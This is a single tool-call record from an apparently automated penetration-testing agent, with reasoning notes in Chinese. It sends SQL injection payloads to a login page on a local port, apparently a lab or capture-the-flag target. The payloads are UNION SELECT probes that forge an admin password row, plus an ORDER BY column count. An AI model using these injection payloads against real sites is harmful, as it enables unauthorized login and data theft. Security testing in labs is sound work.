# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 并行探测UNION SELECT不同列数伪造密码绕过

## Params

```json
{"@action":"tool_compose","human_readable_thought":"并行探测UNION SELECT不同列数伪造密码绕过","identifier":"union_col_count_probe","next_movements":[{"content":"UNION SELECT列数探测与伪造密码绕过","id":"union_col_probe","op":"add"}],"tool_compose_payload":"[{\"call_id\":\"union_2col\",\"tool_name\":\"do_http_request\",\"call_intent\":\"UNION 2列: username=' UNION SELECT 'admin','testpass123'--\",\"depends_on\":[],\"https\":\"auto\",\"method\":\"POST\",\"post-params\":\"username=' UNION SELECT 'admin','testpass123'--\u0026password=testpass123\u0026submit=submit\",\"timeout\":10,\"url\":\"http://127.0.0.1:32812/index.php\",\"redirect-times\":0,\"show-request\":\"yes\"},{\"call_id\":\"union_3col\",\"tool_name\":\"do_http_request\",\"call_intent\":\"UNION 3列: username=' UNION SELECT 1,'admin','testpass123'--\",\"depends_on\":[],\"https\":\"auto\",\"method\":\"POST\",\"post-params\":\"username=' UNION SELECT 1,'admin','testpass123'--\u0026password=testpass123\u0026submit=submit\",\"timeout\":10,\"url\":\"http://127.0.0.1:32812/index.php\",\"redirect-times\":0,\"show-request\":\"yes\"},{\"call_id\":\"union_4col\",\"tool_name\":\"do_http_request\",\"call_intent\":\"UNION 4列: username=' UNION SELECT 1,2,'admin','testpass123'--\",\"depends_on\":[],\"https\":\"auto\",\"method\":\"POST\",\"post-params\":\"username=' UNION SELECT 1,2,'admin','testpass123'--\u0026password=testpass123\u0026submit=submit\",\"timeout\":10,\"url\":\"http://127.0.0.1:32812/index.php\",\"redirect-times\":0,\"show-request\":\"yes\"},{\"call_id\":\"order_by_1\",\"tool_name\":\"do_http_request\",\"call_intent\":\"ORDER BY 1 确认至少1列\",\"depends_on\":[],\"https\":\"auto\",\"method\":\"POST\",\"post-params\":\"username=admin' ORDER BY 1--\u0026password=x\u0026submit=submit\",\"timeout\":10,\"url\":\"http://127.0.0.1:32812/index.php\",\"redirect-times\":0,\"show-request\":\"yes\"}]"}
```

